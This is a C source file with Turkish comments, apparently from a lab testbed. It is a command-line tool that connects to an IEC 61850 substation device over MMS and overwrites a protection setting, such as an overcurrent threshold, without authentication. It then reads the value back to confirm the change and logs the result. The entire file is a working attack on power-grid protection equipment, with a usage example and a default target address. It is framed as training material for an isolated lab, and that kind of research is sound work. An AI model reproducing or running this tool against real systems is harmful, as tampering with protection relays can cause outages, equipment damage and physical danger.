/*
 * ============================================================================
 *  mms_attacker.c — MMS yazma araci (koruma parametresi tahrifati)
 * ============================================================================
 *  TESTBED / EGITIM AMACLIDIR. Yalnizca izole laboratuvar ortaminda
 *  (station bus VLAN20) kullanilmalidir.
 *
 *  Amac:
 *    IEC 61850 MMS Client olarak baglanip FC=SP bir veri nesnesine yazar.
 *    Ornek: IED2_PROT/LD1/PTRC1.ThresF1.setVal (asiri akim esigi).
 *    libiec61850 sunucusunda FC_SP yazimi varsayilan olarak ACIKTIR; bu,
 *    kimlik dogrulama olmadan koruma parametresinin degistirilebilmesi
 *    zafiyetini gosterir.
 *
 *  Kullanim:
 *    ./mms_attacker -h 10.10.20.212 -r IED2_PROTLD1/PTRC1.ThresF1.setVal -v 50
 *
 *  NOT: libiec61850 model tabanli sunucuda MMS domain adi IED+LD bilesimidir
 *       (or. IED2_PROTLD1), bu yuzden "IED2_PROT/LD1/..." DEGIL "IED2_PROTLD1/..."
 *      -h <ip>     Hedef IED IP (varsayilan: 10.10.20.212)
 *      -p <port>   MMS portu (varsayilan: 102)
 *      -r <ref>    Nesne referansi (zorunlu)
 *      -v <deger>  Yazilacak float deger (varsayilan: 0)
 *
 *  Basari kosulu:
 *    Yazim IED_ERROR_OK VE geri-okunan deger hedef degere yakin ise
 *    cikis kodu 0, aksi halde 1.
 *
 *  Cikti:
 *    logs/attack_log.csv ->
 *      <ts>,mms_write,<ref>,<deger>,<OK|ERR>[,readback=<x>]
 * ============================================================================
 */
#include "iec61850_client.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/time.h>
#include <time.h>

static void now_ts(char *buf, size_t len) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    struct tm *t = localtime(&tv.tv_sec);
    char base[32];
    strftime(base, sizeof(base), "%Y-%m-%dT%H:%M:%S", t);
    snprintf(buf, len, "%s.%03ld", base, tv.tv_usec / 1000);
}

int main(int argc, char **argv) {
    const char *host = "10.10.20.212";
    const char *ref = NULL;
    int port = 102;
    double value = 0.0;
    int use_bool = 0;
    int bool_value = 0;

    int i;
    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "-h") == 0 && i + 1 < argc) host = argv[++i];
        else if (strcmp(argv[i], "-p") == 0 && i + 1 < argc) port = atoi(argv[++i]);
        else if (strcmp(argv[i], "-r") == 0 && i + 1 < argc) ref = argv[++i];
        else if (strcmp(argv[i], "-v") == 0 && i + 1 < argc) value = atof(argv[++i]);
        else if (strcmp(argv[i], "-b") == 0 && i + 1 < argc) { use_bool = 1; bool_value = atoi(argv[++i]) ? 1 : 0; }
        else if (strcmp(argv[i], "-?") == 0) {
            printf("Kullanim: %s -r <ref> [-h ip] [-p port] [-v deger] [-b 0|1]\n", argv[0]);
            return 0;
        }
    }

    if (!ref) {
        fprintf(stderr, "HATA: -r <nesne referansi> gerekli\n");
        return 2;
    }

    printf("========================================================\n");
    printf(" MMS YAZMA ARACI — yalnizca izole testbed ortami\n");
    printf("========================================================\n");
    printf(" Hedef  : %s:%d\n", host, port);
    printf(" Nesne  : %s\n", ref);
    printf(" Deger  : %.3f\n", value);
    printf("--------------------------------------------------------\n");

    IedClientError err;
    IedConnection con = IedConnection_create();
    IedConnection_connect(con, &err, host, port);
    if (err != IED_ERROR_OK) {
        printf("[HATA] Baglanti basarisiz (err=%d)\n", err);
        IedConnection_destroy(con);
        return 1;
    }

    MmsValue *val = use_bool ? MmsValue_newBoolean((bool)bool_value)
                             : MmsValue_newFloat((float)value);
    IedConnection_writeObject(con, &err, ref, IEC61850_FC_SP, val);
    MmsValue_delete(val);

    int rc = 1;
    char status[16] = "ERR";
    double readback = -1.0;

    if (err == IED_ERROR_OK) {
        MmsValue *rb = IedConnection_readObject(con, &err, ref, IEC61850_FC_SP);
        if (err == IED_ERROR_OK && rb) {
            if (use_bool) {
                readback = MmsValue_getBoolean(rb) ? 1.0 : 0.0;
                MmsValue_delete(rb);
                if ((int)readback == bool_value) {
                    strcpy(status, "OK");
                    rc = 0;
                }
            } else {
                readback = (double)MmsValue_toFloat(rb);
                MmsValue_delete(rb);
                double diff = readback - value;
                if (diff < 0) diff = -diff;
                if (diff < 0.5) {
                    strcpy(status, "OK");
                    rc = 0;
                }
            }
        }
        printf("[MMS] Yazim tamam. Geri-okuma = %.3f (hedef %.3f)\n", readback, value);
    } else {
        printf("[HATA] Yazim basarisiz (err=%d)\n", err);
    }

    IedConnection_close(con);
    IedConnection_destroy(con);

    FILE *log = fopen("logs/attack_log.csv", "a");
    if (log) {
        char ts[64];
        now_ts(ts, sizeof(ts));
        fprintf(log, "%s,mms_write,%s,%.3f,%s,readback=%.3f\n",
                ts, ref, value, status, readback);
        fclose(log);
    }

    return rc;
}
